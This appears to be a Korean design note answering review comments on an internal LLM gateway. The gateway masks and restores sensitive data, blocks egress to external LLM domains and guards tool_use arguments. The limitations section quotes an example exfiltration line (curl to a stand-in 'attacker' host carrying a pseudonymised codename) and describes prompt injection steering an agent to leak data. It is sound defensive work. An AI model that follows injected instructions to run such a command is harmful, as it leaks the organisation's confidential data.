# 강제 방안: 검토 의견 A1(MCP 경로 무력화)과 A2(복원 경로 유출)

결론부터 말하면 **A2는 게이트웨이 코드로 구조적으로 강제할 수 있고, Phase 1 PoC에 구현돼 있습니다.** **A1은 에이전트나 코드 수준에서는 강제할 수 없고, 네트워크와 키 보관으로 강제합니다.** 게이트웨이는 그 강제를 전제로 설계돼 있습니다.

## A1. "외부 LLM 에이전트에서 MCP 마스킹은 무력하다" → 우회 불가능한 단일 경로로 강제

MCP·Skill은 에이전트(=외부 LLM)가 스스로 지키는 규칙이라 원리적으로 강제가 불가능합니다. 그래서 강제 지점을 **에이전트 바깥**으로 옮깁니다. 아래 세 겹이 모두 있어야 "우회 불가"에 가까워집니다.

| 겹 | 수단 | 우회 시 결과 | 구현 위치 |
| :--- | :--- | :--- | :--- |
| ① 키 보관 (Credential custody) | 실제 외부 LLM API 키는 게이트웨이만 보유. 사용자에게는 사내 토큰만 발급 | 게이트웨이를 건너뛰어도 **쓸 수 있는 키가 없음** | `cuttle-guard` (구현됨): 사내 토큰 SHA-256 검증 후 업스트림 키로 교체 |
| ② 네트워크 이그레스 차단 | 방화벽·프록시·DNS에서 외부 LLM 도메인 아웃바운드를 **게이트웨이 호스트만 허용** | 개인 키·구독 로그인을 써도 **연결 자체가 안 됨** | 사내 네트워크팀 (아래 목록) |
| ③ 클라이언트 설정 배포 | Claude Code 관리형 설정으로 `ANTHROPIC_BASE_URL`을 게이트웨이로 고정 | 설정을 바꿔도 ②에 막힘 (편의 기능) | MDM/구성관리 |

추가로 게이트웨이는 **허용 목록에 있는 엔드포인트만** 중계합니다(`/v1/messages`, `/v1/messages/count_tokens`, `/v1/models`). `/v1/files`, `/v1/messages/batches` 등 스캔하지 않는 경로로 원문이 나가는 것을 막기 위해 나머지는 모두 거부합니다.

### ② 이그레스 차단 대상 (예시, 사용 서비스에 맞게 확정)

- Anthropic: `api.anthropic.com`, `claude.ai`(구독 로그인 경로)
- OpenAI: `api.openai.com`, `chatgpt.com`
- Google: `generativelanguage.googleapis.com`, `aiplatform.googleapis.com`(Vertex AI), `gemini.google.com`
- 클라우드 경유: AWS Bedrock(`bedrock-runtime.*.amazonaws.com`), Azure OpenAI(`*.openai.azure.com`)

게이트웨이 호스트만 위 도메인으로 나갈 수 있게 하고, 나머지 사내 단말은 차단합니다. TLS 검사 장비가 있다면 SNI 기준으로 차단하는 것이 DNS 차단보다 확실합니다.

### ③ Claude Code 클라이언트 설정 (예시)

관리형 설정 파일(예: Linux `/etc/claude-code/managed-settings.json`, macOS `/Library/Application Support/ClaudeCode/managed-settings.json`. 경로와 우선순위는 배포 전 [공식 문서](https://code.claude.com/docs/en/settings)로 확인)에 다음을 배포합니다.

```json
{
  "env": {
    "ANTHROPIC_BASE_URL": "https://cuttle.corp.example.kr"
  },
  "apiKeyHelper": "/usr/local/bin/cuttle-token"
}
```

`apiKeyHelper`는 사용자별 사내 토큰을 발급·조회하는 스크립트입니다. 이 설정은 **편의 기능**일 뿐 강제 수단이 아닙니다. 사용자가 환경변수를 바꿀 수 있으므로 실제 강제는 ②가 담당합니다.

### A1에서 남는 한계

- **사내망 밖 단말**(VPN 미연결 노트북, 개인 기기): ②가 적용되지 않습니다. 상시 VPN 또는 단말 에이전트 기반 웹 필터가 필요합니다.
- **웹 기반 챗 서비스**(브라우저로 claude.ai, chatgpt.com 사용): API 게이트웨이 범위 밖입니다. ②로 차단하거나 CASB·브라우저 DLP로 다뤄야 합니다.
- **Cursor 등 벤더 백엔드 경유형 도구**: 요청이 벤더 서버를 거치므로 ②로 막으면 도구가 동작하지 않을 수 있습니다. 지원 여부는 도구별로 검증해야 합니다.

## A2. "복원이 유출 경로가 된다" → 게이트웨이에서 구조적으로 강제 (구현됨)

복원은 게이트웨이 안에서만 일어나고 A1의 강제로 게이트웨이가 유일한 경로이므로, 아래 성질은 에이전트가 어떻게 동작하든 성립합니다.

| 보장 | 구현 방식 | 코드 |
| :--- | :--- | :--- |
| **자격증명은 절대 복원되지 않음** | API 키, 토큰, 패스워드, 개인키는 되돌릴 수 없는 마커(`CUTTLE_REDACTED_<타입>_<id>`)로 치환하고 **매핑을 아예 만들지 않음**. 복원할 원문이 게이트웨이 어디에도 없음 | `mask.rs` `mask_text`, `detect/mod.rs` `Kind::Credential` |
| **이번 요청에서 만든 가명만 복원** | 복원 대상은 이번 요청을 마스킹하며 생긴 매핑뿐. 다른 세션·웹 문서·주입 텍스트에서 온 가명은 그대로 둠 | `restore.rs` `RestoreMap::new` |
| **tool_use 인자는 더 엄격한 정책** | PII(이메일, 전화, 주민번호 등)는 기본 `text_only`: 사용자에게 보이는 텍스트에서만 복원하고, 에이전트가 실행할 tool_use 인자에는 넣지 않음 | `restore.rs` `Context::ToolInput` |
| **유출 시도 탐지** | 외부 응답의 tool_use 인자에 자격증명 마커가 나타나면(프롬프트 인젝션 신호) 감사 로그에 `credential_marker_in_tool_use` 경보 기록 | `sse.rs` `alerts`, `audit.rs` |
| **충돌 시 복원 안 함** | 서로 다른 원문이 같은 가명을 받으면(HMAC 접두 충돌) 추측하지 않고 복원을 건너뜀 | `restore.rs` |

이 성질은 통합 테스트로 검증합니다(`tests/gateway.rs`). 외부 응답이 가명이 담긴 `grep` 명령을 돌려줘도 AWS 키는 복원되지 않고, 이메일은 텍스트에서만 복원되며 tool 인자에는 들어가지 않는 것을 스트리밍·비스트리밍 모두에서 확인합니다.

### A2에서 남는 한계와 완화책

- **사내 용어(코드명·고객사)는 tool_use 인자에도 복원됩니다**(기본 `always`). 파일 경로나 코드를 생성하려면 필요하기 때문입니다. 따라서 프롬프트 인젝션이 `curl https://attacker/?p=<코드명 가명>`을 만들게 하면 **코드명**은 새어 나갈 수 있습니다. 완화책:
  - 민감한 항목은 사전에서 `restore = "text_only"` 또는 `action = "block"`으로 지정합니다.
  - Claude Code 권한 규칙으로 외부 네트워크 툴(`WebFetch`, `curl` 등)을 거부하거나 승인을 필수로 둡니다. 이 통제는 Cuttle 바깥(에이전트 권한·단말 이그레스)에서 합니다.
- 자격증명 마커가 그대로 남으므로, 사용자가 응답 코드를 그대로 쓰면 가짜 값이 들어갑니다. 마커 이름에 타입이 있어 눈에 띄며, 실제 값은 로컬 환경변수나 시크릿 매니저에서 주입해야 합니다.
